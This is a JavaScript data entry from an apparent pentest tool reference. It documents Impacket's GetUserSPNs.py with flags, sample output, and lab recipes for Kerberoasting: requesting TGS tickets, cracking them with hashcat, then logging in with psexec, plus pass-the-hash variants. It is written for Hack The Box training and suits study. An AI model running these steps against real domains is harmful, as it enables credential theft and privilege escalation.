// NullPath Tool — Impacket-GetUserSPNs (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'impacket-getuserspns', name: 'Impacket-GetUserSPNs', category: ToolCategory.ACTIVE_DIRECTORY, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: 'https://github.com/fortra/impacket', github: 'https://github.com/fortra/impacket',
  attackPhases: [AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Kerberoasting from Linux — request TGS tickets for cracking service account passwords.',
    longDescription: 'GetUserSPNs.py is Impacket\'s Kerberoasting tool. It queries Active Directory for user accounts with Service Principal Names (SPNs), requests their TGS tickets, and outputs hashcat-compatible hashes. The TGS tickets are encrypted with the service account\'s password — if it\'s weak, you can crack it offline.',
    keyCapabilities: [
      'Enumerate accounts with SPNs', 'Request TGS tickets', 'Output hashcat-compatible hashes (mode 13100)',
      'Target specific users', 'Pass-the-hash authentication', 'Kerberos authentication',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install impacket-scripts', notes: 'Pre-installed as GetUserSPNs.py' }], verifyCommand: 'GetUserSPNs.py -h', requiredPrivileges: 'Valid domain user credentials' },
  coreConcepts: [
    { name: 'Key Flags', items: [
      { flag: 'domain/user:password', name: 'Auth', description: 'Domain credentials for LDAP query', difficulty: Difficulty.BEGINNER },
      { flag: '-dc-ip', name: 'DC IP', description: 'Domain Controller IP', difficulty: Difficulty.BEGINNER },
      { flag: '-request', name: 'Request TGS', description: 'Actually request the TGS tickets (not just enumerate)', difficulty: Difficulty.BEGINNER },
      { flag: '-outputfile', name: 'Output', description: 'Save hashes to file', difficulty: Difficulty.BEGINNER },
      { flag: '-target-domain', name: 'Target Domain', description: 'Query different domain (for trust abuse)', difficulty: Difficulty.ADVANCED },
      { flag: '-hashes', name: 'PTH', description: 'Authenticate with NTLM hash', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'List Kerberoastable Accounts', command: 'GetUserSPNs.py domain.htb/user:password -dc-ip 10.10.10.x', explanation: 'List all accounts with SPNs (service accounts). These are Kerberoastable.', output: 'ServicePrincipalName    Name       MemberOf                         PasswordLastSet\n----------------------  ---------  -------------------------------  -------------------\nMSSQLSvc/db01:1433      svc_sql    CN=Domain Admins                 2024-01-15 12:00:00\nHTTP/web01              svc_web                                     2023-06-01 08:00:00', nextStep: 'Request the TGS tickets with -request flag.' },
    { title: 'Extract Hashes for Cracking', command: 'GetUserSPNs.py domain.htb/user:password -dc-ip 10.10.10.x -request -outputfile kerberoast.txt', explanation: 'Request TGS tickets and save hashcat-compatible hashes.', nextStep: 'hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt' },
  ],
  intermediateUsage: [
    { title: 'Pass-the-Hash', command: 'GetUserSPNs.py domain.htb/user -hashes aad3b435b51404eeaad3b435b51404ee:NTLM_HASH -dc-ip 10.10.10.x -request', explanation: 'Kerberoast using NTLM hash instead of plaintext password.' },
    { title: 'Target Specific User', command: 'GetUserSPNs.py domain.htb/user:password -dc-ip 10.10.10.x -request -target-domain domain.htb', explanation: 'Focus on specific high-value service accounts.' },
  ],
  htbRecipes: [
    { name: 'Kerberoast → Crack → Domain Admin', frequency: HTBFrequency.COMMON, difficulty: Difficulty.INTERMEDIATE, commands: [
      { step: 1, command: 'GetUserSPNs.py domain.htb/user:password -dc-ip 10.10.10.x -request -outputfile hashes.txt', description: 'Extract TGS hashes' },
      { step: 2, command: 'hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt', description: 'Crack service account password' },
      { step: 3, command: 'psexec.py domain.htb/svc_sql:cracked_password@10.10.10.x', description: 'Login as service account' },
    ], seenIn: ['HTB Active', 'HTB Forest', 'HTB Cascade'] },
  ],
  commonMistakes: [
    { mistake: 'Forgetting -request flag', why: 'Without -request, only lists accounts. Doesn\'t extract hashes.', fix: 'Always: GetUserSPNs.py ... -request -outputfile hashes.txt' },
    { mistake: 'Not prioritizing high-privilege accounts', why: 'Cracking a low-privilege service account wastes time.', fix: 'Check MemberOf column. Prioritize accounts in Domain Admins or Administrators.' },
    { mistake: 'Only trying rockyou.txt', why: 'Service accounts may use longer or custom passwords.', fix: 'Try: rockyou.txt first, then custom wordlists from cewl, then rules-based attacks.' },
  ],
  seeAlso: { tools: ['rubeus', 'hashcat', 'bloodhound', 'crackmapexec'], technologies: [], externalLinks: [] },
};
